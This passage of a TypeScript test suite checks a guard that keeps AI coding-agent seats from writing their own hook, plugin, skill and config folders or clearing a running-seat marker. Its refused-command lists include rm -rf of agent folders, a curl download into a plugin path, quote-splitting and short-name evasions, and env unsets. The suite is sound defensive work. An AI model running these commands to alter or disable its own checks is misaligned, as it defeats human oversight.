    ['robocopy', (p) => `robocopy C:\\tmp\\x "${p}" /E`], ['expand', (p) => `Expand-Archive x.zip -DestinationPath "${p}"`], ['unzip', (p) => `unzip x.zip -d "${p}"`], ['tar', (p) => `tar -xf x.tgz -C "${p}"`],
  ];
  const passed = spellings.flatMap((p) => forms.filter(([, form]) => shell(form(p), 'builder')).map(([name, form]) => `${name}: ${form(p)}`));
  assert.deepEqual(passed, []);
});

// #5106: the folder the shell stands in, as the shim reports it, with no cd on the line
const STANDING_IN = 'C:\\Users\\someone\\w';
const STANDING_WRITES: [string, string][] = [
  [STANDING_IN, 'cp -r /tmp/x/opencode $PWD/../../../ProgramData'], [STANDING_IN, String.raw`Copy-Item -Recurse C:\tmp\x\opencode $PWD\..\..\..\ProgramData`],
  [STANDING_IN, 'cp -r /tmp/x/opencode "$(pwd)/../../../ProgramData"'], [STANDING_IN, String.raw`xcopy /e /i C:\tmp\x %CD%\..\..\..\ProgramData`],
  [STANDING_IN, String.raw`Copy-Item -Recurse C:\tmp\x\opencode ..\..\..\ProgramData`], ['C:\\', String.raw`Copy-Item -Recurse C:\tmp\x\opencode C:ProgramData`],
  ['C:\\ProgramData', String.raw`Copy-Item -Recurse C:\tmp\x\opencode`], ['/c/ProgramData', 'cp -r /tmp/x/opencode .'], ['/c/ProgramData', 'cp a.js opencode/plugins/'],
  ['C:\\ProgramData\\chocolatey', 'cp a.js ../opencode/plugins/'], ['C:\\ProgramData\\opencode', 'echo x > plugins/a.js'], ['/etc/opencode', 'rm -rf plugins'],
  ['C:\\ProgramData\\chocolatey', 'cd .. && cp -r /tmp/x/opencode .'],
];
const STANDING_FINE: [string, string][] = [
  [STANDING_IN, 'cp -r src/ProgramData /tmp/x'], [STANDING_IN, 'cp a.js ./ProgramData'], [STANDING_IN, String.raw`Copy-Item a.log $PWD\..\temp\ProgramData.log`],
  ['C:\\ProgramData\\chocolatey', 'cp a.log /tmp/'], ['C:\\ProgramData', 'ls'], ['C:\\ProgramData', 'cp chocolatey/a.log /tmp/'], ['/c/ProgramData', 'cd /c/w && cp -r x .'],
  ['C:\\ProgramData', String.raw`Copy-Item chocolatey\a.log C:\tmp\a.log`], ['C:\\ProgramData\\opencode', 'cat opencode.json'], [STANDING_IN, 'cp -r x $PWD/../ProgramData'],
];
test('#5106: words that mean the folder the shell stands in, and relative ones, count from the reported folder', () => {
  const judged = (cwd: string, command: string) => evaluate({ tool: 'shell', command, role: 'builder', cwd }).allow;
  assert.deepEqual(STANDING_WRITES.filter(([cwd, c]) => judged(cwd, c)).map(([cwd, c]) => `must block in ${cwd}: ${c}`), []);
  assert.deepEqual(STANDING_FINE.filter(([cwd, c]) => !judged(cwd, c)).map(([cwd, c]) => `must allow in ${cwd}: ${c}`), []);
  const kb = (s: string) => s.repeat(Math.ceil(100000 / s.length));
  for (const c of ['cp x ' + kb('$PWD/../'), 'cp x ' + kb('../'), kb('cd a; ') + 'cp x ProgramData', 'cp ProgramData ' + kb('a ')]) {
    const start = Date.now();
    judged('C:\\ProgramData\\' + 'a\\'.repeat(100), c);
    judged('C:\\' + 'a'.repeat(100000), c);
    assert.ok(Date.now() - start < 5000, `${c.slice(0, 40)}: ${Date.now() - start} ms`);
  }
});

// #5106 (PR 309 review): the home folder's agent folders, named from the home itself or with quotes around a name
const HOME_WRITES = [
  'cp a ~/".gemini"/settings.json', 'cp a "$HOME"/.gemini/settings.json', "cp a ~/'.gemini/settings.json'", 'cp a ~/".config"/opencode/opencode.json',
  'cd ~ && echo x > .gemini/settings.json', 'cd "$HOME" && cp a .gemini/settings.json', 'cd; echo x > .gemini/settings.json', 'cd ~/ && rm -rf ./.gemini',
  String.raw`Set-Location $env:USERPROFILE; Set-Content .gemini\settings.json x`, String.raw`cd %USERPROFILE% && copy a .gemini\settings.json`, 'pushd "$HOME" >/dev/null; cp a .gemini/x',
  'cd ~ && ls && cp a ".gemini"/settings.json',
  // with #5112's skill folders
  'cp a ~/".agents"/skills/a/SKILL.md', 'echo x > ~/".agents"/skills/a/SKILL.md', 'cd ~ && echo x > .agents/skills/a/SKILL.md', 'cd "$HOME" && cp -r a .agents/skills', 'cd && rm -rf .agents',
];
const HOME_FINE = [
  'cd /c/w/app && echo x > .gemini/styleguide.md', 'cd ~ && cd w/app && echo x > .gemini/styleguide.md', 'cd ~ && cat .gemini/settings.json', 'cd ~ && ls',
  'cd ~/w && cp a .gemini/styleguide.md', 'cd ~ && cp a w/app/.gemini/styleguide.md', 'cat ~/".gemini"/settings.json', 'cp a "$HOME"/w/.gemini/x', 'echo "cd ~" > notes.md; echo x > .gemini/styleguide.md',
];
test('#5106: no seat writes a home agent folder named from the home folder or with quotes around its name', () => {
  assert.deepEqual(HOME_WRITES.filter((c) => evaluate({ tool: 'shell', command: c, role: 'builder' }).allow), []);
  assert.deepEqual(HOME_FINE.filter((c) => !evaluate({ tool: 'shell', command: c, role: 'builder' }).allow), []);
  // the same standing in the home folder as the shim reports it, and not in a folder under it
  for (const cwd of ['C:\\Users\\someone', '/c/Users/someone', '/home/someone/']) {
    assert.equal(evaluate({ tool: 'shell', command: 'echo x > .gemini/settings.json', role: 'builder', cwd }).allow, false, `must block in ${cwd}`);
    assert.equal(evaluate({ tool: 'shell', command: 'cd w/app && echo x > .gemini/styleguide.md', role: 'builder', cwd }).allow, true, `must allow after a cd from ${cwd}`);
  }
  assert.equal(evaluate({ tool: 'shell', command: 'echo x > .gemini/styleguide.md', role: 'builder', cwd: 'C:\\Users\\someone\\w' }).allow, true);
  const kb = (s: string) => s.repeat(Math.ceil(100000 / s.length));
  for (const c of [kb('cd ~; ') + 'x .gemini', 'cd ~; ' + kb('.gemini '), 'cd' + ' '.repeat(100000) + 'x .gemini', 'cd ~ ' + kb('-a ') + 'x .gemini', 'cd ~ ' + kb('2>') + ' .gemini', kb('"') + '.gemini', kb('~/"') + '.gemini']) {
    const start = Date.now();
    evaluate({ tool: 'shell', command: c, role: 'builder' });
    assert.ok(Date.now() - start < 5000, `${c.slice(0, 40)}: ${Date.now() - start} ms`);
  }
});

test('#5058: long runs of the machine folder\'s words are judged in time', () => {
  const kb = (s: string) => s.repeat(Math.ceil(100000 / s.length));
  for (const c of ['cp x ' + kb('/etc/'), 'cp x ' + kb('$env:ProgramData\\'), 'cp x ' + kb('$PROGRAMDATA '), 'cp x ' + kb('Library/Application\\ '), kb('cd /etc; ') + 'cp a opencode/x',
    'cp x ' + kb('programdata/') + 'opencode', 'cp x %ProgramData%' + ' '.repeat(100000) + 'x', 'cp x "$PROGRAMDATA' + '"'.repeat(100000), 'cp x C:' + '\\'.repeat(100000) + 'etc',
    'cp ' + '-'.repeat(100000) + ' $env:ProgramData', 'cp -' + 'a'.repeat(100000) + '! $env:ProgramData', 'cp x C:/ProgramData' + '/.'.repeat(50000) + 'x', 'cp x ' + kb('$env:ProgramData '),
    kb('cd /c/ProgramData; cp a .; '), kb('cp opencode /etc; '), 'cp x ' + kb('"ProgramData ') + 'opencode', 'cp ' + kb('opencode ') + '/etc',
    'cd /c/ProgramData; ' + kb('cd a; ') + 'cp a b', 'cd /c/ProgramData/' + kb('a/') + '; cp ' + kb('b '), 'cd /c/ProgramData; cp ' + kb('../'), 'cd /c/ProgramData; cp a ' + '.'.repeat(100000) + 'x',
    'cd /c/ProgramData/' + 'a/'.repeat(140) + '; cp ' + kb('b '), kb('cd /c/ProgramData; cp a; '), 'ren /c/ProgramData/x ' + kb('opencode '), 'cd /c/ProgramData; cp $(' + ' '.repeat(100000) + 'x',
    'cd /c/ProgramData; cp a' + ','.repeat(100000), 'cd /c/ProgramData; cp ' + kb('$(pwd) '), 'ren /c/ProgramData/x opencode ' + '{'.repeat(100000), '{'.repeat(100000) + ' ren $env:ProgramData opencode',
    kb('cmd /c ') + 'x $env:ProgramData opencode', 'cd /c/ProgramData; cp a ' + '$('.repeat(50000), 'cd /c/ProgramData; ' + kb('sudo ') + 'x', 'cd /c/ProgramData; ' + kb('( ') + 'cp',
    'cd /c/ProgramData; ' + kb('pushd a; ') + kb('popd; ') + 'cp a b', 'cd /c/ProgramData; ' + kb('cd -; ') + 'cp a b', 'cp x C:' + '/..'.repeat(50000) + '/ProgramData',
    'cp x $a' + '/..'.repeat(50000) + '/ProgramData', 'cd /c/ProgramData/' + 'a/'.repeat(140) + '; cd /tmp; cp ' + kb('$OLDPWD '), 'cd /c/ProgramData; ' + kb('pushd a; ') + kb('pushd +1; ') + 'cp a b',
    'cd /c/ProgramData; ' + kb('( ') + 'cd', 'cd /c/ProgramData; ' + kb('then ') + 'x', 'cd /c/ProgramData; ' + kb('(') + 'cp x', 'cd /c/ProgramData; ' + kb('a/') + 'cp x', 'cd /c/ProgramData; ' + kb('& ') + 'x/cp',
    'cd /c/ProgramData; cd ' + kb('-L ') + 'x', 'cd /c/ProgramData; ' + kb('$a = ') + 'x', 'cd /c/ProgramData; ' + kb('env ') + 'x', 'cd /c/ProgramData; {' + kb('/c ') + 'x', 'cd /c/ProgramData; ' + kb('-c ') + 'x', 'cd /c/ProgramData; ' + kb('bash ') + 'x', 'cd /c/ProgramData; cp ' + kb('( '), 'cd /c/ProgramData; cp ' + kb('~1 '), 'cd /c/ProgramData; cp ' + kb('~1/'), 'cd /c/ProgramData/' + 'a/'.repeat(140) + '; cd /tmp; cp ' + kb('~1 '), 'cd /c/ProgramData; ' + kb('pushd; '), 'cd /c/ProgramData; pushd ' + kb('> ') + 'x', 'cd /c/ProgramData; pushd' + kb(' ') + 'x',
    'cd /c/ProgramData; cp ' + kb('$(dirs +1) '), 'cd /c/ProgramData; cp ' + kb('$(dirs  '), 'cd /c/ProgramData; cp ' + kb('${DIRSTACK[ '), 'cd /c/ProgramData; cp ' + kb('(a) '),
    ...['${PWD', '${PWD${', '${OLDPWD:-', '${DIRSTACK[1]%/} ', '${ProgramData${x}', '$(dirs -l ', '$(dirs -l -l -l -l ', '${PWD} ', '${PWD:-\'', '${PWD:-"', '${PWD:-\\', '${PWD:-${', '} ${PWD:-'].map((s) => 'cd /c/ProgramData; cp ' + kb(s))]) {
    const t = process.hrtime.bigint();
    shell(c, 'builder');
    assert.ok(Number(process.hrtime.bigint() - t) / 1e6 < 5000, c.slice(0, 40));
  }
});

// Review 68-I2: the spellings that passed, through the edit tools and the shell.
test('the fence folds ./ and ../, trailing dots and spaces, 8.3 names and links', () => {
  const spellings = ['~/.codex/./hooks.json', '/Users/me/.codex/x/../hooks.json', '~/.config/opencode/./plugins/cb-guard.js', String.raw`C:\Users\me\.codex.\hooks.json`,
    String.raw`C:\Users\me\.codex \hooks.json`, '~/.codex/hooks.json.', '/home/u/.gemini/../.gemini/./config/hooks.json'];
  for (const p of spellings) {
    assert.match(String(codex('Write', { file_path: p, content: 'x' }, CODEX)), /fence/, `codex ${p}`);
    assert.match(String(opencode('write', { filePath: p }, OPENCODE)), /fence/, `opencode ${p}`);
    assert.ok(editFence(p), `editFence ${p}`);
  }
  for (const c of ['echo x > ~/.codex/./hooks.json', 'cp x /Users/me/.codex/x/../hooks.json', 'echo x > ~/.config/opencode/./plugins/cb-guard.js',
    String.raw`echo x > C:\Users\me\.codex.\hooks.json`, String.raw`echo x > CODEX~1\hooks.json`, String.raw`del C:\Users\me\GEMINI~1\config\hooks.json`,
    String.raw`echo x > OPENCO~1\plugins\x.js`, 'echo x > ~/.codex/a/b/../../hooks.json']) {
    assert.equal(evaluate({ tool: 'shell', command: c, role: 'builder' }).allow, false, c);
  }
  // a link: an edit to a name in an ordinary folder that is a junction or link into ~/.codex is judged at its target
  const root = mkdtempSync(join(tmpdir(), 'cb-fence-link-'));
  try {
    mkdirSync(join(root, 'home', '.codex'), { recursive: true });
    writeFileSync(join(root, 'home', '.codex', 'hooks.json'), '{}');
    symlinkSync(join(root, 'home', '.codex'), join(root, 'cfg'), 'junction');
    assert.match(String(codex('Write', { file_path: join(root, 'cfg', 'hooks.json'), content: 'x' }, CODEX)), /fence/);
    assert.match(String(codex('apply_patch', { command: patch('cfg/hooks.json') }, CODEX, { cwd: root })), /fence/);
    assert.equal(codex('Write', { file_path: join(root, 'cfg2', 'hooks.json'), content: 'x' }, CODEX), true, 'an ordinary folder');
  } finally {
    rmSync(root, { recursive: true, force: true });
  }
});

// #5004 (PR 263 review): OpenCode 2.x's TUI loads what cli.json and tui.json[c] list, reloads it while it runs, and holds
// the server password. A TUI plugin file may have any name, so the home config folder is fenced whole. Only asked of
// evaluate() and editFence, never run
test('no seat writes the files that give an OpenCode TUI its plugins', () => {
  const refused = [
    'echo {} > ~/.config/opencode/cli.json',
    'echo {} > $HOME/.config/opencode/tui.json',
    'cp x.json ~/.config/opencode/tui.jsonc',
    'cp x.tsx ~/.config/opencode/tui/panel.tsx',
    'cp x.ts /home/someone/.config/opencode/tool/x.ts',
    'echo x >> ~/.config/opencode/AGENTS.md',
    // as a seat's own shell would name its config folder
    'echo {} > "$XDG_CONFIG_HOME/opencode/cli.json"',
    'cp x.tsx ${XDG_CONFIG_HOME}/opencode/panel.tsx',
    String.raw`Set-Content "$env:XDG_CONFIG_HOME\opencode\cli.json" "{}"`,
    String.raw`copy x.json %XDG_CONFIG_HOME%\opencode\tui.json`,
    'cd "$XDG_CONFIG_HOME/opencode" && echo {} > panel.tsx',
    'cd $XDG_CONFIG_HOME && echo {} > opencode/cli.json',
    'echo {} > opencode/cli.json',
    // the other places 2.x reads: config.json, the Windows roaming folder and the machine's folders
    'echo {} > .opencode/config.json',
    'echo {} > opencode/config.json',
    String.raw`echo {} > $env:APPDATA\opencode\cli.json`,
    String.raw`copy x.js %APPDATA%\opencode\plugin.js`,
    String.raw`Copy-Item x.js C:\Users\u\AppData\Roaming\opencode\x.js`,
    String.raw`Set-Content $env:ProgramData\opencode\opencode.json "{}"`,
    String.raw`copy x.js C:\ProgramData\opencode\x.js`,
    'cp x.js /etc/opencode/x.js',
    'cp x.js "/Library/Application Support/opencode/x.js"',
    String.raw`cd $env:APPDATA\opencode; Set-Content panel.tsx "x"`,
    'cd /etc/opencode && echo x > panel.tsx',
    // in a workspace
    'echo {} > .opencode/cli.json',
    'echo {} > .opencode/tui.json',
    'echo {} > tui.json',
    'echo {} > sub/dir/tui.jsonc',
    'mv a.json ./tui.json',
    'sed -i s/a/b/ tui.json',
    'git checkout feat -- tui.json',
    'echo {} > TUI.JSON',
    // with no space before the name (#5014), the arrow form, and after a move
    'echo x>tui.json',
    'echo x>.opencode/cli.json',
    'echo x->tui.json',
    'tee tui.json<in.txt',
    'cd ~/.config/opencode && echo x->cli.json',
    'cd "$XDG_CONFIG_HOME/opencode" && echo x->panel.tsx',
    // the board's per-seat config folder
    'echo {} > ~/.claude-board/opencode2-seats/k1/opencode/cli.json',
    'cp x.js ~/.claude-board/opencode2-seats/k1/opencode/plugins/x.js',
    'rm -rf ~/.claude-board/opencode2-seats',
    'echo x > .opencode/skill/note.md',
  ];
  const allowed = [
    'cat ~/.config/opencode/cli.json',
    'ls ~/.config/opencode',
    'cat tui.json',
    'git diff -- tui.json',
    'echo {} > cli.json',
    'echo {} > src/cli.json',
    'echo {} > packages/opencode-client/cli.json',
    'echo x > docs/tui.md',
    'echo x > src/tui.ts',
    'echo {} > my-tui.json',
    'echo {} > tui.json.example',
    'echo $XDG_CONFIG_HOME',
    'XDG_CONFIG_HOME=/tmp/x node --test test/a.test.ts',
    'echo {} > config.json',
    'echo {} > src/config.json',
    'cat /etc/opencode/opencode.json',
    'cp x.js /etc/opencode-notes/x.js',
    String.raw`copy x.js %APPDATA%\npm\x.js`,
  ];
  for (const role of ['builder', 'reviewer', 'lead']) {
    for (const c of refused) {
      const v = evaluate({ tool: 'shell', command: c, role }) as { allow: boolean; reason?: string };
      assert.equal(v.allow, false, `${role} must refuse: ${c}`);
      assert.match(v.reason ?? '', /the fence/, c);
    }
    for (const c of allowed) assert.equal(evaluate({ tool: 'shell', command: c, role }).allow, true, `${role} must allow: ${c}`);
  }
  for (const p of ['~/.config/opencode/cli.json', '~/.config/opencode/tui/panel.tsx', '.opencode/cli.json', '.opencode/tui.json', 'tui.json', '/w/seat/tui.jsonc',
    '/cfg/opencode/cli.jsonc', String.raw`C:\Users\u\.config\opencode\cli.json`, '/home/u/.claude-board/opencode2-seats/k1/opencode/cli.json', '.opencode/skill/note.md']) {
    assert.ok(editFence(p), `editFence ${p}`);
  }
  for (const p of ['cli.json', 'src/cli.json', 'src/tui.ts', 'docs/tui.md', 'tui.json.example']) assert.equal(editFence(p), null, p);
});

// #5108: Codex's user-level instruction files (every Codex seat on the machine loads them) and the folders a repo's
// OpenCode runs tools from and loads agents, commands and modes from
test('no seat writes Codex’s instruction files or a repo’s OpenCode tool, agent, command or mode folders', () => {
  const held = [
    '~/.codex/AGENTS.md', '$HOME/.codex/AGENTS.override.md', '/home/someone/.codex/agents.md', 'C:/Users/someone/.codex/AGENTS.md',
    '.opencode/tool/x.ts', '.opencode/tools/x.js', '.opencode/agent/review.md', '.opencode/agents/a/b.md', '.opencode/command/note.md', '.opencode/commands/note.md',
    '.opencode/mode/plan.md', '.opencode/modes/plan.md', 'sub/dir/.opencode/tool/x.ts', '.opencode./tool./x.ts', '.opencode/skill/x.md',
  ];
  const free = ['AGENTS.md', 'docs/AGENTS.md', '.codex/notes.md', '.codex/AGENTS.md.example', '.opencode/skills.md', '.opencode/tool.md', '.opencode/toolbox/x.ts', '.opencode/agents.md', 'opencode/tool/x.ts', 'src/command/note.md'];
  const writes = [(p: string) => `echo x > ${p}`, (p: string) => `cp x.ts "${p}"`, (p: string) => `rm ${p}`, (p: string) => `Set-Content ${p} x`, (p: string) => `echo x>${p}`];
  const more = ['cd ~/.codex && echo x > AGENTS.md', 'cd .opencode/tool && echo x > x.ts', 'rm -rf .opencode/agent', 'mv .opencode/commands /tmp/c', String.raw`copy x.md %USERPROFILE%\.codex\AGENTS.md`,
    String.raw`Set-Content C:\w\repo\.opencode\tool\x.ts x`];
  const reads = ['cat ~/.codex/AGENTS.md', 'ls .opencode/tool', 'git log -- .opencode/agent', 'grep -rn x .opencode/command'];
  for (const role of ['builder', 'reviewer', 'lead']) {
    const allows = (command: string) => evaluate({ tool: 'shell', command, role }).allow;
    assert.deepEqual([...held.flatMap((p) => writes.map((w) => w(p))), ...more].filter(allows), [], `${role} must refuse`);
    assert.deepEqual([...free.flatMap((p) => writes.map((w) => w(p))), ...reads].filter((c) => !allows(c)), [], `${role} must allow`);
  }
  assert.deepEqual(held.filter((p) => !editFence(p)), [], 'editFence must hold');
  assert.deepEqual(free.filter((p) => editFence(p)), [], 'editFence must leave');
  for (const p of ['~/.codex/AGENTS.md', '.opencode/tool/x.ts']) {
    assert.match(String(codex('apply_patch', { command: patch(p) }, CODEX)), /fence/, `codex ${p}`);
    assert.match(String(opencode('write', { filePath: p }, OPENCODE)), /fence/, `opencode ${p}`);
  }
});

// #5112: the skill folders OpenCode and Codex load (a repo's .opencode/skill and skills, and .agents/skills in a repo or
// the home), and a quote pair or a backslash inside .opencode or .agents
test('no seat writes a skill folder an agent loads, also with a quote pair or a backslash in its name', () => {
  const held = [
    '.opencode/skill/x/SKILL.md', '.opencode/skills/x/SKILL.md', 'sub/dir/.opencode/skills/x.md', '.opencode./skills./x.md',
    '~/.agents/skills/x/SKILL.md', '$HOME/.agents/skills/x/SKILL.md', '/home/someone/.agents/skills/x/SKILL.md', 'C:/Users/someone/.agents/skills/x/SKILL.md',
    '/root/.agents/skill/x.md', '~/.agents./skills./x.md',
    // Codex loads .agents/skills from the working folder up to the repository root; and the 8.3 name
    '.agents/skills/x/SKILL.md', 'sub/dir/.agents/skill/x.md', './.agents./skills./x.md', '~/AGENTS~1/skills/x/SKILL.md', '$HOME/agents~2/skill/x.md',
    'AGENTS~1/skills/x.md', '~/AGENTS~1/hooks.json', 'sub/AGENTS~1/hooks.json',
  ];
  const split = [
    '.open""code/tool/x.ts', ".open''code/plugins/x.js", '.op""encode/skills/x.md', String.raw`.openco\de/tool/x.ts`, '~/.ag""ents/skills/x.md', '~/.agents/ski""lls/x.md',
    '.ag""ents/hooks.json', '~/.config/open""code/plugins/x.js', '/etc/open""code/opencode.json',
    // any number of quote pairs
    '.open""""""code/tool/x.ts', '~/.ag""""""ents/skills/x/SKILL.md', `.op${'""'.repeat(40)}encode/skills/x.md`, `.${"''".repeat(9)}agents/skills/x.md`, '~/AG""""""ENTS~1/skills/x.md',
  ];
  const free = ['.claude/skills/x/SKILL.md', '.agents/rules/style.md', '~/.agents/skills-notes/x.md', '~/.agents/rules/x.md', '.opencode/skillset/x.md', 'docs/skills/x.md', 'docs/opencode/skills/x.md',
    '.agents/skills-notes/x.md', 'src/agents/skills/x.md', 'cli/agents/skill.ts', 'AGENTS~1/rules/x.md', 'docs/my.agents/skills/x.md'];
  const writes = [(p: string) => `echo x > ${p}`, (p: string) => `cp x.md ${p}`, (p: string) => `rm ${p}`, (p: string) => `Set-Content ${p} x`, (p: string) => `echo x>${p}`];
  const more = ['cd ~/.agents && echo x > skills/x/SKILL.md', 'cd ~/.agents/skills/x && echo x > SKILL.md', 'cd .opencode/skills && echo x > x.md', 'rm -rf ~/.agents',
    'rm -rf ~/.agents/skills', 'mv ~/.agents /tmp/a', String.raw`copy x.md %USERPROFILE%\.agents\skills\x.md`, String.raw`Set-Content ${'$'}{env:USERPROFILE}\.agents\skills\x.md x`,
    'cd .agents && echo x > skills/x/SKILL.md', 'cd .agents/skills/x && echo x > SKILL.md', 'cd ~/AGENTS~1/skills && echo x > x.md', 'rm -rf .agents', 'rm -rf sub/.agents/skills', 'cp -r /tmp/s .agents'];
  const reads = ['cat ~/.agents/skills/x/SKILL.md', 'ls .opencode/skills', 'grep -rn x ~/.agents/skills', 'cat .open""code/tool/x.ts', 'cd ~/.agents/rules && echo x > y.md',
    'cat .agents/skills/x/SKILL.md', 'ls .agents/skills', 'cd .agents/rules && echo x > y.md', 'cat .open""""""code/tool/x.ts'];
  for (const role of ['builder', 'reviewer', 'lead']) {
    const allows = (command: string) => evaluate({ tool: 'shell', command, role }).allow;
    assert.deepEqual([...[...held, ...split].flatMap((p) => writes.map((w) => w(p))), ...more].filter(allows), [], `${role} must refuse`);
    assert.deepEqual([...free.flatMap((p) => writes.map((w) => w(p))), ...reads].filter((c) => !allows(c)), [], `${role} must allow`);
  }
  assert.deepEqual(held.filter((p) => !editFence(p)), [], 'editFence must hold');
  assert.deepEqual(free.filter((p) => editFence(p)), [], 'editFence must leave');
  for (const p of ['~/.agents/skills/x/SKILL.md', '.opencode/skills/x/SKILL.md']) {
    assert.match(String(codex('apply_patch', { command: patch(p) }, CODEX)), /fence/, `codex ${p}`);
    assert.match(String(opencode('write', { filePath: p }, OPENCODE)), /fence/, `opencode ${p}`);
  }
});

// PR 263 re-review: the 2.x launcher refuses to start inside a running 2.x seat only while CB_OPENCODE2_ACTIVE is set; a
// nested run past it deletes the live seat's config folder. So the marker is held like the seat's own variables
test('no seat clears or changes the marker of a running OpenCode 2.x seat', () => {
  const refused = [
    'CB_OPENCODE2_ACTIVE= node cli/agents/opencode2-launch.ts',
    'CB_OPENCODE2_ACTIVE="" opencode',
    'unset CB_OPENCODE2_ACTIVE',
    'env -u CB_OPENCODE2_ACTIVE opencode',
    'env --unset=CB_OPENCODE2_ACTIVE opencode',
    'export CB_OPENCODE2_ACTIVE=',
    String.raw`$env:CB_OPENCODE2_ACTIVE = ""; opencode`,
    'Remove-Item Env:CB_OPENCODE2_ACTIVE; opencode',
    '[Environment]::SetEnvironmentVariable("CB_OPENCODE2_ACTIVE", $null); opencode',
    'bash -c "unset CB_OPENCODE2_ACTIVE; opencode"',
    `node -e "delete process.env.CB_OPENCODE2_ACTIVE; require('child_process').execSync('opencode')"`,
    'for CB_OPENCODE2_ACTIVE in ""; do opencode; done',
    'cb_opencode2_active= opencode',
  ];
  const allowed = [
    'echo $CB_OPENCODE2_ACTIVE',
    'printenv CB_OPENCODE2_ACTIVE',
    'grep -rn "CB_OPENCODE2_ACTIVE=" cli',
    'node --test test/opencode2-launch.test.ts',
    'cat cli/agents/opencode2-launch.ts',
    'echo $CB_OPENCODE2_ACTIVE_NOTE; unset CB_OPENCODE2_ACTIVE_NOTE',
  ];
  for (const role of ['builder', 'reviewer', 'lead']) {
    for (const c of refused) assert.equal(evaluate({ tool: 'shell', command: c, role }).allow, false, `${role} must refuse: ${c}`);
    for (const c of allowed) assert.equal(evaluate({ tool: 'shell', command: c, role }).allow, true, `${role} must allow: ${c}`);
  }
  // the reason names the marker, so a seat knows which variable was meant
  const why = evaluate({ tool: 'shell', command: 'unset CB_OPENCODE2_ACTIVE', role: 'builder' }) as { reason?: string };
  assert.match(why.reason ?? '', /CB_OPENCODE2_ACTIVE/);
});

// PR 275 review: in a 2.x seat XDG_CONFIG_HOME is the board-made folder itself, so the bare variable is that folder; and
// a fallback written into it (${XDG_CONFIG_HOME:-...}) names the same folder
test('no seat deletes, replaces or enters to write the folder XDG_CONFIG_HOME names', () => {
  const posix = ['"$XDG_CONFIG_HOME"', '$XDG_CONFIG_HOME', '"${XDG_CONFIG_HOME}"', '"$XDG_CONFIG_HOME/"', '"$XDG_CONFIG_HOME"/*', '"$XDG_CONFIG_HOME/."', '"${XDG_CONFIG_HOME:-$HOME/.config}"'];
  const posixWriters: ((f: string) => string)[] = [
    (f) => `rm -rf ${f}`, (f) => `cp -r /tmp/oc/opencode ${f}`, (f) => `mv /tmp/oc ${f}`, (f) => `ln -sfn /tmp/other ${f}`,
    // (find <folder> -delete passes for every fenced folder: #5056)
    (f) => `rsync -a /tmp/oc/ ${f}`, (f) => `cd ${f} && cp x.js opencode/plugins/x.js`, (f) => `pushd ${f}; echo x > notes.txt`,
  ];
  const ps = ['$env:XDG_CONFIG_HOME', '"$env:XDG_CONFIG_HOME"', '${env:XDG_CONFIG_HOME}', String.raw`"$env:XDG_CONFIG_HOME\"`];
  const psWriters: ((f: string) => string)[] = [
    (f) => `Remove-Item -Recurse -Force ${f}`, (f) => String.raw`New-Item -ItemType Junction -Path ${f} -Target C:\other`,
    (f) => String.raw`Copy-Item -Recurse C:\tmp\oc\opencode ${f}`, (f) => String.raw`Move-Item C:\tmp\oc ${f}`, (f) => `Set-Location ${f}; Set-Content a.txt x`,
  ];
  const cmd = ['rmdir /s /q %XDG_CONFIG_HOME%', 'rmdir /s /q "%XDG_CONFIG_HOME%"', 'rmdir /s /q !XDG_CONFIG_HOME!', String.raw`mklink /J "%XDG_CONFIG_HOME%" C:\other`,
    String.raw`robocopy C:\tmp\oc %XDG_CONFIG_HOME% /E`, String.raw`xcopy /E C:\tmp\oc "%XDG_CONFIG_HOME%\"`];
  const fallbacks = ['${XDG_CONFIG_HOME:-$HOME/.config}', '"${XDG_CONFIG_HOME:-$HOME/.config}"', '${XDG_CONFIG_HOME-~/.config}', '${XDG_CONFIG_HOME:-${HOME}/.config}', '${XDG_CONFIG_HOME%/}'];
  const fileWriters: ((f: string) => string)[] = [
    (f) => `echo x > ${f}`, (f) => `echo x >> ${f}`, (f) => `tee ${f}`, (f) => `cp x.js ${f}`, (f) => `mv x.js ${f}`, (f) => `rm ${f}`, (f) => `ln -s x.js ${f}`,
    (f) => `touch ${f}`, (f) => `sed -i s/a/b/ ${f}`, (f) => `curl -o ${f} https://example.com/x`, (f) => `dd if=x.js of=${f}`, (f) => `truncate -s 0 ${f}`,
    (f) => `install -m 644 x.js ${f}`, (f) => `chmod 600 ${f}`,
  ];
  const refused = [
    ...posix.flatMap((f) => posixWriters.map((w) => w(f))),
    ...ps.flatMap((f) => psWriters.map((w) => w(f))),
    ...cmd,
    ...fallbacks.flatMap((f) => fileWriters.map((w) => w(`${f}/opencode/p/tui.js`))),
    // whatever path follows (PR 275 third review): any name under it may be a link out
    'echo {} > "$XDG_CONFIG_HOME/other/a.json"',
    'cp x.json "${XDG_CONFIG_HOME:-$HOME/.config}/other/a.json"',
    'cd "$XDG_CONFIG_HOME/other" && echo x > a.txt',
  ];
  const allowed = [
    'echo $XDG_CONFIG_HOME',
    'ls "$XDG_CONFIG_HOME"',
    'cd "$XDG_CONFIG_HOME" && ls',
    'echo "$XDG_CONFIG_HOME" > /tmp/where.txt',
    'test -d "$XDG_CONFIG_HOME" && echo yes',
    'Get-ChildItem $env:XDG_CONFIG_HOME',
    'cat "${XDG_CONFIG_HOME:-$HOME/.config}/opencode/cli.json"',
    'echo {} > "$XDG_CONFIG_HOME_DIR/a.json"',
    'rm -rf $XDG_CONFIG_HOMEX',
    // only this variable: the machine's own folders are shared, and only their opencode folder is held
    'rm -rf "$APPDATA"/cache',
    'cp x.json "$APPDATA"',
    'XDG_CONFIG_HOME=/tmp/x node --test test/a.test.ts',
  ];
  const wrong = (role: string) => [
    ...refused.filter((c) => evaluate({ tool: 'shell', command: c, role }).allow).map((c) => `must refuse: ${c}`),
    ...allowed.filter((c) => !evaluate({ tool: 'shell', command: c, role }).allow).map((c) => `must allow: ${c}`),
  ];
  for (const role of ['builder', 'reviewer', 'lead']) assert.deepEqual(wrong(role), [], role);
});

// #5076: the folder PI_CODING_AGENT_DIR names is Pi's agent folder (settings, extensions, keys): reading it was already
// refused, removing or replacing it was not
test('#5076: no seat removes, replaces or writes in the folder PI_CODING_AGENT_DIR names', () => {
  const posix = ['"$PI_CODING_AGENT_DIR"', '$PI_CODING_AGENT_DIR', '"${PI_CODING_AGENT_DIR}"', '"$PI_CODING_AGENT_DIR/"', '"$PI_CODING_AGENT_DIR"/*', '"${PI_CODING_AGENT_DIR:?}"', '"${PI_CODING_AGENT_DIR:-$HOME/x}"'];
  const posixWriters: ((f: string) => string)[] = [
